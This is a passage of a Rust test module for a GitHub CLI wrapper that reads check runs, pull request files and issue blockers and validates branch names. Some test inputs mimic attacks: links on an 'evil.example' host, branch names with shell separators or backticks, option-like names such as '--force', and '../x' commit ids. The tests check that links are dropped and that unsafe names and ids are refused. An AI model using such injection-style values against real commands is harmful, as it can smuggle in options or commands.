                name: "gate".into(),
                state: CheckState::Missing,
                conclusion: String::new(),
                url: None,
            }]
        );
    }

    #[test]
    fn a_name_that_is_not_exactly_the_runs_is_missing() {
        let got = gate(&[run("Gate", "completed", Some("success"))]);
        assert_eq!(got.state, CheckState::Missing);
    }

    #[test]
    fn a_skipped_run_is_not_a_result_so_the_check_stays_missing() {
        // The factory's pull request is a draft until the checks pass, and a job guarded by
        // "not a draft" is skipped on it: nothing ran, so nothing passed.
        let got = gate(&[run("gate", "completed", Some("skipped"))]);
        assert_eq!(got.state, CheckState::Missing);
        assert_eq!(got.conclusion, "skipped");
    }

    #[test]
    fn several_runs_of_one_name_fail_before_they_pend_and_pend_before_they_pass() {
        type Run = (&'static str, Option<&'static str>);
        let state = |a: Run, b: Run| gate(&[run("gate", a.0, a.1), run("gate", b.0, b.1)]).state;
        let success: Run = ("completed", Some("success"));
        let neutral: Run = ("completed", Some("neutral"));
        let failure: Run = ("completed", Some("failure"));
        let skipped: Run = ("completed", Some("skipped"));
        let going: Run = ("in_progress", None);
        assert_eq!(state(success, failure), CheckState::Failed);
        // The conclusion and the link are the deciding run's, whichever came first.
        let mixed = gate(&[
            run("gate", "completed", Some("success")),
            with_url(
                run("gate", "completed", Some("failure")),
                "https://github.com/x/y/runs/2".into(),
            ),
        ]);
        assert_eq!(
            mixed,
            CheckStatus {
                name: "gate".into(),
                state: CheckState::Failed,
                conclusion: "failure".into(),
                url: Some("https://github.com/x/y/runs/2".into()),
            }
        );
        assert_eq!(state(going, success), CheckState::Pending);
        assert_eq!(state(success, neutral), CheckState::Passed);
        // A failure is not hidden by a run that is going again, in either order.
        assert_eq!(state(failure, going), CheckState::Failed);
        assert_eq!(state(going, failure), CheckState::Failed);
        // One skipped run among passing ones is not every run passing.
        assert_eq!(state(success, skipped), CheckState::Missing);
        assert_eq!(state(skipped, success), CheckState::Missing);
        // A skipped run does not hide one that is still going, or one that failed.
        assert_eq!(state(skipped, going), CheckState::Pending);
        assert_eq!(state(going, skipped), CheckState::Pending);
        assert_eq!(state(skipped, failure), CheckState::Failed);
        assert_eq!(state(failure, skipped), CheckState::Failed);
    }

    #[test]
    fn of_several_runs_that_decide_alike_the_first_one_listed_is_reported() {
        let got = gate(&[
            with_url(
                run("gate", "completed", Some("failure")),
                "https://github.com/x/y/runs/1".into(),
            ),
            with_url(
                run("gate", "completed", Some("cancelled")),
                "https://github.com/x/y/runs/2".into(),
            ),
        ]);
        assert_eq!(
            got,
            CheckStatus {
                name: "gate".into(),
                state: CheckState::Failed,
                conclusion: "failure".into(),
                url: Some("https://github.com/x/y/runs/1".into()),
            }
        );
    }

    #[test]
    fn checks_reads_every_page() {
        let fake = FakeTracker::answering([Answer::ok(format!(
            "{}\n{}",
            page(&[run("gate", "completed", Some("success"))]),
            page(&[run("lint", "in_progress", None)])
        ))]);
        let got = checks(&fake, REPO, BASE_SHA, &names(&["gate", "lint"])).unwrap();
        assert_eq!(got[0].state, CheckState::Passed);
        assert_eq!(got[1].state, CheckState::Pending);
    }

    #[test]
    fn checks_keeps_a_details_link_only_when_it_is_a_github_one() {
        for url in [
            "https://evil.example/x",
            "https://github.com.evil.example/x",
            "http://github.com/x",
        ] {
            let got = gate(&[with_url(
                run("gate", "completed", Some("failure")),
                url.into(),
            )]);
            assert_eq!(got.url, None, "{url}");
        }
        let none = gate(&[with_url(
            run("gate", "completed", Some("failure")),
            serde_json::Value::Null,
        )]);
        assert_eq!(none.url, None);
    }

    #[test]
    fn checks_refuses_a_commit_that_is_not_a_full_id_before_any_call() {
        for sha in [
            String::new(),
            "main".to_string(),
            "9f8e7d6".to_string(),
            "../x".to_string(),
            BASE_SHA.replace('9', "g"),
        ] {
            let fake = FakeTracker::answering([Answer::ok("[]")]);
            let error = checks(&fake, REPO, &sha, &names(&["gate"])).unwrap_err();
            assert!(is_refused(&error), "{sha}: {error}");
            assert!(fake.calls().is_empty(), "{sha}");
        }
    }

    #[test]
    fn checks_refuses_an_answer_that_is_not_a_list_of_runs() {
        for answer in ["{}", "not json", "[{\"name\":\"gate\"}]"] {
            let fake = FakeTracker::answering([Answer::ok(answer)]);
            let error = checks(&fake, REPO, BASE_SHA, &names(&["gate"])).unwrap_err();
            assert!(is_parse(&error), "{answer}: {error}");
        }
    }

    #[test]
    fn checks_that_gh_cannot_read_is_the_gh_failure() {
        let fake = FakeTracker::answering([Answer::fail(1, "gh: Not Found (HTTP 404)")]);
        let error = checks(&fake, REPO, BASE_SHA, &names(&["gate"])).unwrap_err();
        assert!(matches!(error, TrackerError::NotFound { .. }), "{error}");
    }

    // Changed files.

    #[test]
    fn pull_request_summary_reads_state_checks_totals_and_files_in_one_call() {
        let answer = |state: &str, files: &str| {
            Answer::ok(format!(
                r#"{{"number":7,"title":"Ship it","url":"https://github.com/o/r/pull/7","state":"{state}","isDraft":false,"reviewDecision":"APPROVED","statusCheckRollup":[{{"status":"COMPLETED","conclusion":"FAILURE"}}],"headRefOid":"abc","mergeable":"CONFLICTING","baseRefName":"main","additions":40,"deletions":9,"changedFiles":122,"files":{files}}}"#
            ))
        };
        let fake = FakeTracker::answering([
            answer(
                "OPEN",
                r#"[{"path":"src/a.rs","additions":4,"deletions":1,"changeType":"MODIFIED"}]"#,
            ),
            answer("MERGED", "null"),
            answer("WEIRD", "[]"),
        ]);
        let got = pull_request_summary(&fake, REPO, 7).unwrap();
        assert_eq!(
            fake.calls(),
            vec![args(&[
                "pr",
                "view",
                "7",
                "--repo",
                REPO,
                "--json",
                "number,title,url,state,isDraft,reviewDecision,statusCheckRollup,headRefOid,mergeable,baseRefName,additions,deletions,changedFiles,files",
            ])]
        );
        assert_eq!(
            serde_json::to_value(&got).unwrap(),
            serde_json::json!({
                "pr": {"number": 7, "title": "Ship it", "url": "https://github.com/o/r/pull/7", "state": "open", "draft": false, "checks": "failing", "review": "approved"},
                "mergeable": "conflicting", "base": "main", "added": 40, "removed": 9, "changed": 122,
                "files": [{"path": "src/a.rs", "added": 4, "removed": 1}],
            })
        );
        assert_eq!(pull_request_summary(&fake, REPO, 7).unwrap().files, []);
        assert!(pull_request_summary(&fake, REPO, 7).is_err());
    }

    #[test]
    fn pull_request_summary_says_a_check_still_runs_beside_one_that_failed() {
        use crate::workspaces::Checks;
        let failed = r#"{"status":"COMPLETED","conclusion":"FAILURE"}"#;
        let passed = r#"{"status":"COMPLETED","conclusion":"SUCCESS"}"#;
        let runs = r#"{"status":"IN_PROGRESS","conclusion":""}"#;
        let waits = r#"{"state":"PENDING"}"#;
        for (rollup, checks, running) in [
            (format!("[{failed},{runs}]"), Checks::Failing, true),
            (format!("[{waits},{failed}]"), Checks::Failing, true),
            (format!("[{passed},{runs}]"), Checks::Pending, true),
            (format!("[{failed},{passed}]"), Checks::Failing, false),
            ("null".to_string(), Checks::None, false),
        ] {
            let fake = FakeTracker::answering([Answer::ok(format!(
                r#"{{"number":7,"state":"OPEN","statusCheckRollup":{rollup},"mergeable":"MERGEABLE","baseRefName":"main","additions":0,"deletions":0,"changedFiles":0,"files":[]}}"#
            ))]);
            let got = pull_request_summary(&fake, REPO, 7).unwrap();
            assert_eq!(
                (got.pr.checks, got.checks_running),
                (checks, running),
                "{rollup}"
            );
        }
    }

    fn files_call() -> Vec<String> {
        args(&[
            "api",
            "repos/rawphp/softfac/pulls/7/files?per_page=100",
            "--paginate",
            "--jq",
            "[.[] | {filename, previous_filename}]",
        ])
    }

    #[test]
    fn pull_request_change_reads_the_title_and_the_lines_of_every_page() {
        let fake = FakeTracker::answering([
            Answer::ok(r#"{"title":"feat: a queue"}"#),
            Answer::ok(format!(
                "{}\n{}",
                r#"[{"filename":"a.rs","additions":4,"deletions":0}]"#,
                r#"[{"filename":"b.rs","additions":1,"deletions":9}]"#
            )),
        ]);
        let lines = |path: &str, added, removed| PullFile {
            path: path.into(),
            added,
            removed,
        };
        assert_eq!(
            pull_request_change(&fake, REPO, 7).unwrap(),
            PullChange {
                title: "feat: a queue".into(),
                files: vec![lines("a.rs", 4, 0), lines("b.rs", 1, 9)],
            }
        );
        let mut files = files_call();
        *files.last_mut().unwrap() = "[.[] | {filename, additions, deletions}]".into();
        assert_eq!(
            fake.calls(),
            vec![
                args(&["api", "repos/rawphp/softfac/pulls/7", "--jq", "{title}"]),
                files,
            ]
        );
    }

    #[test]
    fn a_change_github_answers_without_a_title_is_an_unreadable_answer() {
        let fake = FakeTracker::answering([Answer::ok(r#"{"title":null}"#)]);
        assert!(matches!(
            pull_request_change(&fake, REPO, 7),
            Err(TrackerError::Other {
                kind: OtherKind::Parse,
                ..
            })
        ));
    }

    fn file_entries(count: usize) -> String {
        let entries: Vec<serde_json::Value> = (0..count)
            .map(|n| serde_json::json!({"filename": format!("src/f{n}.rs")}))
            .collect();
        serde_json::Value::Array(entries).to_string()
    }

    fn changed(filename: &str, previous: Option<&str>) -> ChangedFile {
        ChangedFile {
            filename: filename.into(),
            previous_filename: previous.map(str::to_string),
        }
    }

    #[test]
    fn pull_request_files_reads_the_files_with_the_exact_call_and_maps_renames() {
        let fake = FakeTracker::answering([Answer::ok(
            r#"[{"filename":"a.rs","previous_filename":null},{"filename":"new.rs","previous_filename":"old.rs"},{"filename":"b.rs"}]"#,
        )]);
        let got = pull_request_files(&fake, REPO, 7).unwrap();
        assert_eq!(fake.calls(), vec![files_call()]);
        assert_eq!(
            got,
            ChangedFiles {
                files: vec![
                    changed("a.rs", None),
                    changed("new.rs", Some("old.rs")),
                    changed("b.rs", None),
                ],
                complete: true,
            }
        );
    }

    #[test]
    fn pull_request_files_reads_every_page() {
        let fake = FakeTracker::answering([Answer::ok(format!(
            "{}\n{}",
            r#"[{"filename":"a.rs"}]"#, r#"[{"filename":"b.rs"}]"#
        ))]);
        let got = pull_request_files(&fake, REPO, 7).unwrap();
        assert_eq!(
            got.files,
            vec![changed("a.rs", None), changed("b.rs", None)]
        );
    }

    #[test]
    fn pull_request_files_is_complete_below_3000_entries_and_incomplete_from_3000() {
        for (count, complete) in [(0, true), (2999, true), (3000, false), (3001, false)] {
            let fake = FakeTracker::answering([Answer::ok(file_entries(count))]);
            let got = pull_request_files(&fake, REPO, 7).unwrap();
            assert_eq!(got.files.len(), count);
            assert_eq!(got.complete, complete, "{count}");
        }
    }

    #[test]
    fn pull_request_files_refuses_an_answer_it_cannot_read() {
        for answer in [
            "{}",
            "not json",
            r#"[{"previous_filename":"a"}]"#,
            r#"[{"filename":""}]"#,
            r#"[{"filename":"a","previous_filename":""}]"#,
        ] {
            let fake = FakeTracker::answering([Answer::ok(answer)]);
            let error = pull_request_files(&fake, REPO, 7).unwrap_err();
            assert!(is_parse(&error), "{answer}: {error}");
        }
    }

    #[test]
    fn pull_request_files_that_gh_cannot_read_is_the_gh_failure() {
        let fake = FakeTracker::answering([Answer::fail(1, "gh: Not Found (HTTP 404)")]);
        let error = pull_request_files(&fake, REPO, 7).unwrap_err();
        assert!(matches!(error, TrackerError::NotFound { .. }), "{error}");
    }

    #[test]
    fn pull_request_files_is_a_tracker_read() {
        let fake = FakeTracker::answering([Answer::ok(r#"[{"filename":"a.rs"}]"#)]);
        let tracker: &dyn Tracker = &fake;
        let got = tracker.pull_request_files(REPO, 7).unwrap();
        assert_eq!(got.files, vec![changed("a.rs", None)]);
        assert_eq!(fake.calls(), vec![files_call()]);
    }

    // Actions-only checks.

    fn actions_call() -> Vec<String> {
        args(&[
            "api",
            &format!(
                "repos/rawphp/softfac/commits/{BASE_SHA}/check-runs?per_page=100&filter=latest&app_id=15368"
            ),
            "--paginate",
            "--jq",
            "[.check_runs[] | {name, status, conclusion, html_url, app_id: .app.id}]",
        ])
    }

    /// A run as the actions read's filter writes it, made by the app `app_id`.
    fn app_run(
        name: &str,
        status: &str,
        conclusion: Option<&str>,
        app_id: Option<u64>,
    ) -> serde_json::Value {
        serde_json::json!({
            "name": name,
            "status": status,
            "conclusion": conclusion,
            "html_url": format!("https://github.com/rawphp/softfac/actions/runs/1/job/{name}"),
            "app_id": app_id,
        })
    }

    fn actions_run(name: &str, status: &str, conclusion: Option<&str>) -> serde_json::Value {
        app_run(name, status, conclusion, Some(ACTIONS_APP_ID))
    }

    /// The one check `gate` over `runs`, by the actions read.
    fn actions_gate(runs: &[serde_json::Value]) -> CheckStatus {
        let fake = FakeTracker::answering([Answer::ok(page(runs))]);
        actions_checks(&fake, REPO, BASE_SHA, &names(&["gate"]))
            .unwrap()
            .remove(0)
    }

    #[test]
    fn actions_checks_reads_the_actions_runs_with_the_exact_call() {
        let fake = FakeTracker::answering([Answer::ok(page(&[actions_run(
            "gate",
            "completed",
            Some("success"),
        )]))]);
        let got = actions_checks(&fake, REPO, BASE_SHA, &names(&["gate"])).unwrap();
        assert_eq!(fake.calls(), vec![actions_call()]);
        assert_eq!(ACTIONS_APP_ID, 15368);
        assert_eq!(
            got,
            vec![CheckStatus {
                name: "gate".into(),
                state: CheckState::Passed,
                conclusion: "success".into(),
                url: Some("https://github.com/rawphp/softfac/actions/runs/1/job/gate".into()),
            }]
        );
    }

    #[test]
    fn actions_checks_pass_only_on_success() {
        let got = actions_gate(&[actions_run("gate", "completed", Some("success"))]);
        assert_eq!(got.state, CheckState::Passed);
        for conclusion in [
            "neutral",
            "failure",
            "cancelled",
            "timed_out",
            "action_required",
            "stale",
            "something_new",
        ] {
            let got = actions_gate(&[actions_run("gate", "completed", Some(conclusion))]);
            assert_eq!(got.state, CheckState::Failed, "{conclusion}");
            assert_eq!(got.conclusion, conclusion);
        }
        let got = actions_gate(&[actions_run("gate", "completed", None)]);
        assert_eq!(got.state, CheckState::Failed);
        assert_eq!(got.conclusion, "completed");
    }

    #[test]
    fn actions_checks_skipped_is_missing_and_unfinished_is_pending() {
        let got = actions_gate(&[actions_run("gate", "completed", Some("skipped"))]);
        assert_eq!(got.state, CheckState::Missing);
        assert_eq!(got.conclusion, "skipped");
        for status in ["queued", "in_progress", "waiting", "pending"] {
            let got = actions_gate(&[actions_run("gate", status, None)]);
            assert_eq!(got.state, CheckState::Pending, "{status}");
            assert_eq!(got.conclusion, status);
        }
    }

    #[test]
    fn actions_checks_ignore_a_run_another_app_made() {
        for app in [Some(99), None] {
            let got = actions_gate(&[app_run("gate", "completed", Some("success"), app)]);
            assert_eq!(got.state, CheckState::Missing, "{app:?}");
            assert_eq!(got.conclusion, "");
            assert_eq!(got.url, None);
            let got = actions_gate(&[
                app_run("gate", "completed", Some("failure"), app),
                actions_run("gate", "completed", Some("success")),
            ]);
            assert_eq!(got.state, CheckState::Passed, "{app:?}");
        }
    }

    #[test]
    fn actions_checks_rank_failed_over_pending_over_missing_over_passed() {
        let state = |a: serde_json::Value, b: serde_json::Value| actions_gate(&[a, b]).state;
        let success = || actions_run("gate", "completed", Some("success"));
        let failure = || actions_run("gate", "completed", Some("failure"));
        let skipped = || actions_run("gate", "completed", Some("skipped"));
        let going = || actions_run("gate", "in_progress", None);
        assert_eq!(state(success(), failure()), CheckState::Failed);
        assert_eq!(state(failure(), going()), CheckState::Failed);
        assert_eq!(state(going(), success()), CheckState::Pending);
        assert_eq!(state(success(), skipped()), CheckState::Missing);
        assert_eq!(state(skipped(), success()), CheckState::Missing);
        // Of runs that decide alike the first listed is reported.
        let mut first = actions_run("gate", "completed", Some("failure"));
        first["html_url"] = "https://github.com/x/y/runs/1".into();
        let mut second = actions_run("gate", "completed", Some("cancelled"));
        second["html_url"] = "https://github.com/x/y/runs/2".into();
        let got = actions_gate(&[first, second]);
        assert_eq!(got.conclusion, "failure");
        assert_eq!(got.url.as_deref(), Some("https://github.com/x/y/runs/1"));
        // A link that is not GitHub's is dropped.
        let mut odd = actions_run("gate", "completed", Some("failure"));
        odd["html_url"] = "https://evil.example/x".into();
        assert_eq!(actions_gate(&[odd]).url, None);
    }

    #[test]
    fn actions_checks_answer_for_each_name_in_order_and_read_every_page() {
        let fake = FakeTracker::answering([Answer::ok(format!(
            "{}\n{}",
            page(&[actions_run("lint", "in_progress", None)]),
            page(&[actions_run("gate", "completed", Some("success"))])
        ))]);
        let got = actions_checks(&fake, REPO, BASE_SHA, &names(&["gate", "lint", "none"])).unwrap();
        assert_eq!(
            got.iter().map(|c| c.state).collect::<Vec<_>>(),
            vec![CheckState::Passed, CheckState::Pending, CheckState::Missing]
        );
    }

    #[test]
    fn actions_checks_refuse_a_commit_that_is_not_a_full_id_before_any_call() {
        for sha in ["", "main", "9f8e7d6", "../x"] {
            let fake = FakeTracker::answering([Answer::ok("[]")]);
            let error = actions_checks(&fake, REPO, sha, &names(&["gate"])).unwrap_err();
            assert!(is_refused(&error), "{sha}: {error}");
            assert!(fake.calls().is_empty(), "{sha}");
        }
    }

    #[test]
    fn actions_checks_refuse_an_unreadable_answer_and_pass_on_a_gh_failure() {
        for answer in ["{}", "not json", "[{\"name\":\"gate\"}]"] {
            let fake = FakeTracker::answering([Answer::ok(answer)]);
            let error = actions_checks(&fake, REPO, BASE_SHA, &names(&["gate"])).unwrap_err();
            assert!(is_parse(&error), "{answer}: {error}");
        }
        let fake = FakeTracker::answering([Answer::fail(1, "gh: Not Found (HTTP 404)")]);
        let error = actions_checks(&fake, REPO, BASE_SHA, &names(&["gate"])).unwrap_err();
        assert!(matches!(error, TrackerError::NotFound { .. }), "{error}");
    }

    #[test]
    fn actions_checks_is_a_tracker_read() {
        let fake = FakeTracker::answering([Answer::ok(page(&[actions_run(
            "gate",
            "completed",
            Some("success"),
        )]))]);
        let tracker: &dyn Tracker = &fake;
        let got = tracker
            .actions_checks(REPO, BASE_SHA, &names(&["gate"]))
            .unwrap();
        assert_eq!(got[0].state, CheckState::Passed);
        assert_eq!(fake.calls(), vec![actions_call()]);
    }

    #[test]
    fn checks_still_asks_every_app_and_counts_success_and_neutral_of_any_app() {
        for conclusion in ["success", "neutral"] {
            let mut other = run("gate", "completed", Some(conclusion));
            other["app"] = serde_json::json!({"id": 99, "slug": "other"});
            other["app_id"] = 99.into();
            let fake = FakeTracker::answering([Answer::ok(page(&[other]))]);
            let got = checks(&fake, REPO, BASE_SHA, &names(&["gate"])).unwrap();
            assert_eq!(fake.calls(), vec![checks_call()]);
            assert!(!fake.calls()[0][1].contains("app_id"));
            assert_eq!(got[0].state, CheckState::Passed, "{conclusion}");
        }
    }

    // Blockers.

    fn blocked_by_call(issue: &str) -> Vec<String> {
        args(&[
            "api",
            &format!("repos/rawphp/softfac/issues/{issue}/dependencies/blocked_by"),
            "--paginate",
        ])
    }

    fn blocker_row(number: u64, state: &str, repo: &str) -> String {
        format!(
            "{{\"id\":{number},\"number\":{number},\"state\":\"{state}\",\"title\":\"t\",\"repository_url\":\"https://api.github.com/repos/{repo}\",\"labels\":[]}}"
        )
    }

    fn open_blocker(number: u64, repo: &str) -> Blocker {
        Blocker {
            repo: repo.into(),
            number,
            readable: true,
        }
    }

    #[test]
    fn an_issue_with_no_blockers_has_no_open_blockers() {
        let fake = FakeTracker::answering([Answer::ok("[]")]);
        assert_eq!(open_blockers(&fake, REPO, 14).unwrap(), vec![]);
        assert_eq!(fake.calls(), vec![blocked_by_call("14")]);
    }

    #[test]
    fn a_closed_blocker_is_resolved_whatever_closed_it() {
        let fake = FakeTracker::answering([Answer::ok(format!(
            "[{},{}]",
            blocker_row(13, "closed", "rawphp/softfac"),
            blocker_row(12, "closed", "rawphp/other")
        ))]);
        assert_eq!(open_blockers(&fake, REPO, 14).unwrap(), vec![]);
    }

    #[test]
    fn only_the_exact_rest_state_closed_resolves_a_blocker_any_other_state_still_blocks() {
        let fake = FakeTracker::answering([Answer::ok(format!(
            "[{},{},{}]",
            blocker_row(13, "unknown", "rawphp/softfac"),
            blocker_row(12, "CLOSED", "rawphp/softfac"),
            blocker_row(11, "closed", "rawphp/softfac")
        ))]);
        assert_eq!(
            open_blockers(&fake, REPO, 14).unwrap(),
            vec![
                open_blocker(13, "rawphp/softfac"),
                open_blocker(12, "rawphp/softfac")
            ]
        );
    }

    #[test]
    fn open_blockers_keep_the_repo_they_are_in() {
        let fake = FakeTracker::answering([Answer::ok(format!(
            "[{},{},{}]",
            blocker_row(13, "open", "rawphp/softfac"),
            blocker_row(12, "closed", "rawphp/softfac"),
            blocker_row(7, "open", "acme/widgets")
        ))]);
        assert_eq!(
            open_blockers(&fake, REPO, 14).unwrap(),
            vec![
                open_blocker(13, "rawphp/softfac"),
                open_blocker(7, "acme/widgets")
            ]
        );
    }

    #[test]
    fn blockers_on_every_page_are_read() {
        // `gh api --paginate` may print each page as its own array.
        let fake = FakeTracker::answering([Answer::ok(format!(
            "[{}][{}]",
            blocker_row(1, "closed", "rawphp/softfac"),
            blocker_row(2, "open", "rawphp/softfac")
        ))]);
        assert_eq!(
            open_blockers(&fake, REPO, 14).unwrap(),
            vec![open_blocker(2, "rawphp/softfac")]
        );
    }

    #[test]
    fn blockers_that_cannot_be_read_are_an_error() {
        let spawn = FakeTracker::new();
        let error = open_blockers(&spawn, REPO, 14).unwrap_err();
        assert!(
            matches!(&error, TrackerError::Other { kind: OtherKind::NotStarted, message: m } if m.contains("cannot start")),
            "{error}"
        );

        let failed = FakeTracker::answering([Answer::fail(1, "Not Found")]);
        assert!(is_failed(&open_blockers(&failed, REPO, 14).unwrap_err()));

        for stdout in ["oops", "", "{\"message\":\"x\"}"] {
            let fake = FakeTracker::answering([Answer::ok(stdout)]);
            let error = open_blockers(&fake, REPO, 14).unwrap_err();
            assert!(is_parse(&error), "{stdout}: {error}");
        }
    }

    #[test]
    fn an_open_blocker_whose_repo_is_unknown_is_an_error_not_a_guess() {
        for row in [
            "{\"number\":3,\"state\":\"open\"}",
            "{\"number\":3,\"state\":\"open\",\"repository_url\":\"x\"}",
        ] {
            let fake = FakeTracker::answering([Answer::ok(format!("[{row}]"))]);
            let error = open_blockers(&fake, REPO, 14).unwrap_err();
            assert!(is_parse(&error), "{row}: {error}");
        }
    }

    fn rest_call(repo: &str, issue: &str) -> Vec<String> {
        args(&["api", &format!("repos/{repo}/issues/{issue}")])
    }

    #[test]
    fn text_blockers_of_a_body_without_the_section_read_nothing() {
        let fake = FakeTracker::answering([]);
        assert_eq!(
            text_blockers(&fake, REPO, 14, "## Cause\nSee #5\n").unwrap(),
            vec![]
        );
        assert_eq!(text_blockers(&fake, REPO, 14, "").unwrap(), vec![]);
        assert!(fake.calls().is_empty());
    }

    #[test]
    fn text_blockers_are_the_named_issues_that_are_not_closed() {
        let fake = FakeTracker::answering([
            Answer::ok("{\"number\":13,\"state\":\"open\",\"title\":\"t\"}"),
            Answer::ok("{\"number\":7,\"state\":\"closed\"}"),
            Answer::ok("{\"number\":5,\"state\":\"open\"}"),
        ]);
        assert_eq!(
            text_blockers(
                &fake,
                REPO,
                14,
                "## Depends on\n#13, acme/widgets#7 and #5\n\n## Fix\n#99\n"
            )
            .unwrap(),
            vec![open_blocker(13, REPO), open_blocker(5, REPO)]
        );
        // The body is the caller's: no call reads it.
        assert_eq!(
            fake.calls(),
            vec![
                rest_call(REPO, "13"),
                rest_call("acme/widgets", "7"),
                rest_call(REPO, "5"),
            ]
        );
    }

    #[test]
    fn text_blockers_resolved_once_every_named_issue_is_closed() {
        let fake = FakeTracker::answering([Answer::ok("{\"state\":\"closed\"}")]);
        assert_eq!(
            text_blockers(&fake, REPO, 14, "## Depends on\n#13\n").unwrap(),
            vec![]
        );
    }

    #[test]
    fn only_the_exact_rest_state_closed_resolves_a_named_issue_any_other_still_blocks() {
        let fake = FakeTracker::answering([
            Answer::ok("{\"state\":\"CLOSED\"}"),
            Answer::ok("{\"state\":\"unknown\"}"),
            Answer::ok("{\"state\":\"closed\"}"),
        ]);
        assert_eq!(
            text_blockers(&fake, REPO, 14, "## Depends on\n#13, #12, #11\n").unwrap(),
            vec![open_blocker(13, REPO), open_blocker(12, REPO)]
        );
    }

    #[test]
    fn a_depends_on_section_naming_more_than_the_cap_is_an_error_before_any_is_read() {
        let refs = |count: usize| {
            let named = (1..=count)
                .map(|at| format!("#{at}"))
                .collect::<Vec<_>>()
                .join(" ");
            format!("## Depends on\n{named}\n")
        };

        let over = FakeTracker::answering([]);
        let error = text_blockers(&over, REPO, 14, &refs(MAX_DEPENDS_ON + 1)).unwrap_err();
        assert!(is_parse(&error), "{error}");
        assert!(error.to_string().contains(&format!("{REPO}#14")), "{error}");
        assert!(over.calls().is_empty());

        let at_cap = FakeTracker::answering(
            (0..MAX_DEPENDS_ON).map(|_| Answer::ok("{\"state\":\"closed\"}")),
        );
        assert_eq!(
            text_blockers(&at_cap, REPO, 14, &refs(MAX_DEPENDS_ON)).unwrap(),
            vec![]
        );
        assert_eq!(at_cap.calls().len(), MAX_DEPENDS_ON);
    }

    #[test]
    fn a_named_issue_that_cannot_be_read_is_an_open_blocker_not_an_error() {
        let body = "## Depends on\n#5, #13\n";
        let missing = FakeTracker::answering([
            Answer::fail(1, "gh: Not Found (HTTP 404)"),
            Answer::ok("{\"state\":\"closed\"}"),
        ]);
        assert_eq!(
            text_blockers(&missing, REPO, 14, body).unwrap(),
            vec![Blocker {
                repo: REPO.into(),
                number: 5,
                readable: false,
            }]
        );
        assert_eq!(
            missing.calls(),
            vec![
                args(&["api", &format!("repos/{REPO}/issues/5")]),
                args(&["api", &format!("repos/{REPO}/issues/13")]),
            ]
        );

        let failed = FakeTracker::answering([Answer::fail(1, "gh: Server Error (HTTP 502)")]);
        let error = text_blockers(&failed, REPO, 14, body).unwrap_err();
        assert!(!matches!(error, TrackerError::NotFound { .. }), "{error}");

        let oops = FakeTracker::answering([Answer::ok("oops")]);
        assert!(is_parse(&text_blockers(&oops, REPO, 14, body).unwrap_err()));

        let empty = FakeTracker::answering([Answer::ok("{}")]);
        assert!(is_parse(
            &text_blockers(&empty, REPO, 14, body).unwrap_err()
        ));
    }

    // Pull requests on a head.

    const PR_LIST_FIELDS: &str = "number,url,headRefName,baseRefName,isCrossRepository,author";

    fn listed_pr(number: u64, head: &str) -> String {
        serde_json::json!({
            "number": number,
            "url": format!("https://github.com/rawphp/softfac/pull/{number}"),
            "state": "OPEN",
            "headRefName": head,
            "baseRefName": "main",
            "isCrossRepository": false,
            "author": {"login": "rawphp"},
        })
        .to_string()
    }

    fn pr_list_call(head: &str) -> Vec<String> {
        args(&[
            "pr",
            "list",
            "--repo",
            REPO,
            "--state",
            "open",
            "--head",
            head,
            "--limit",
            "100",
            "--json",
            PR_LIST_FIELDS,
        ])
    }

    #[test]
    fn open_pull_requests_on_head_lists_the_open_pull_requests_from_the_branch_with_the_exact_call()
    {
        // `gh pr list --json author` carries more than the login; a blank login is nobody.
        let second = serde_json::json!({
            "number": 15,
            "url": "https://github.com/rawphp/softfac/pull/15",
            "headRefName": "t3code/abc",
            "baseRefName": "dev",
            "isCrossRepository": true,
            "author": {"id": "", "is_bot": false, "login": "", "name": ""},
        });
        let fake = FakeTracker::answering([Answer::ok(format!(
            "[{},{second}]",
            listed_pr(14, "t3code/abc")
        ))]);
        assert_eq!(
            open_pull_requests_on_head(&fake, REPO, "t3code/abc").unwrap(),
            vec![
                OpenPullRequest {
                    number: 14,
                    url: "https://github.com/rawphp/softfac/pull/14".into(),
                    head_ref: "t3code/abc".into(),
                    base_ref: "main".into(),
                    cross_repository: false,
                    author: Some("rawphp".into()),
                },
                OpenPullRequest {
                    number: 15,
                    url: "https://github.com/rawphp/softfac/pull/15".into(),
                    head_ref: "t3code/abc".into(),
                    base_ref: "dev".into(),
                    cross_repository: true,
                    author: None,
                },
            ]
        );
        assert_eq!(fake.calls(), vec![pr_list_call("t3code/abc")]);
    }

    // The runner's case, `gh pr list` half: it prints a bot as `app/<slug>` already, and the
    // GraphQL shape (`__typename`) is read alike. The runner's other half, the listing
    // `openPullRequestsClosing`, is not ported, so only this listing applies.
    #[test]
    fn a_pull_request_a_github_app_opened_is_by_app_slug_in_both_listings_as_gh_pr_list_names_it() {
        let pull = |author: serde_json::Value| {
            serde_json::json!({
                "number": 16,
                "url": "https://github.com/rawphp/softfac/pull/16",
                "headRefName": "t3code/abc",
                "baseRefName": "main",
                "isCrossRepository": false,
                "author": author,
            })
        };
        for (author, expected) in [
            (
                serde_json::json!({"id": "", "is_bot": true, "login": "app/superset-app", "name": ""}),
                "app/superset-app",
            ),
            (
                serde_json::json!({"__typename": "User", "login": "superset-app"}),
                "superset-app",
            ),
            (
                serde_json::json!({"__typename": "Bot", "login": "superset-app"}),
                "app/superset-app",
            ),
        ] {
            let fake = FakeTracker::answering([Answer::ok(format!("[{}]", pull(author.clone())))]);
            let got = open_pull_requests_on_head(&fake, REPO, "t3code/abc").unwrap();
            assert_eq!(got[0].author.as_deref(), Some(expected), "{author}");
        }
    }

    #[test]
    fn open_pull_requests_on_head_is_empty_when_the_branch_has_none() {
        let fake = FakeTracker::answering([Answer::ok("[]")]);
        assert_eq!(
            open_pull_requests_on_head(&fake, REPO, "t3code/abc").unwrap(),
            vec![]
        );
    }

    #[test]
    fn open_pull_requests_on_head_refuses_a_branch_name_that_could_be_taken_for_an_option_before_calling_gh()
     {
        for head in ["-x", "--force", "a b", "a..b", "", "a\u{1}b"] {
            let fake = FakeTracker::answering([Answer::ok("[]")]);
            let error = open_pull_requests_on_head(&fake, REPO, head).unwrap_err();
            assert!(is_refused(&error), "{head:?}: {error}");
            assert!(fake.calls().is_empty(), "{head:?}");
        }
    }

    #[test]
    fn keep_a_plain_ref_name_safe_as_one_argument_to_git() {
        for name in ["t3code/abc", "feat/x;y", "t3/x`y`"] {
            assert!(is_plain_ref_name(name), "{name}");
        }
        for name in ["", "-x", "--force", "a b", "a..b", "a\u{1}b", "a\tb"] {
            assert!(!is_plain_ref_name(name), "{name:?}");
        }
    }

    #[test]
    fn let_only_an_ordinary_branch_name_into_a_command_a_session_runs() {
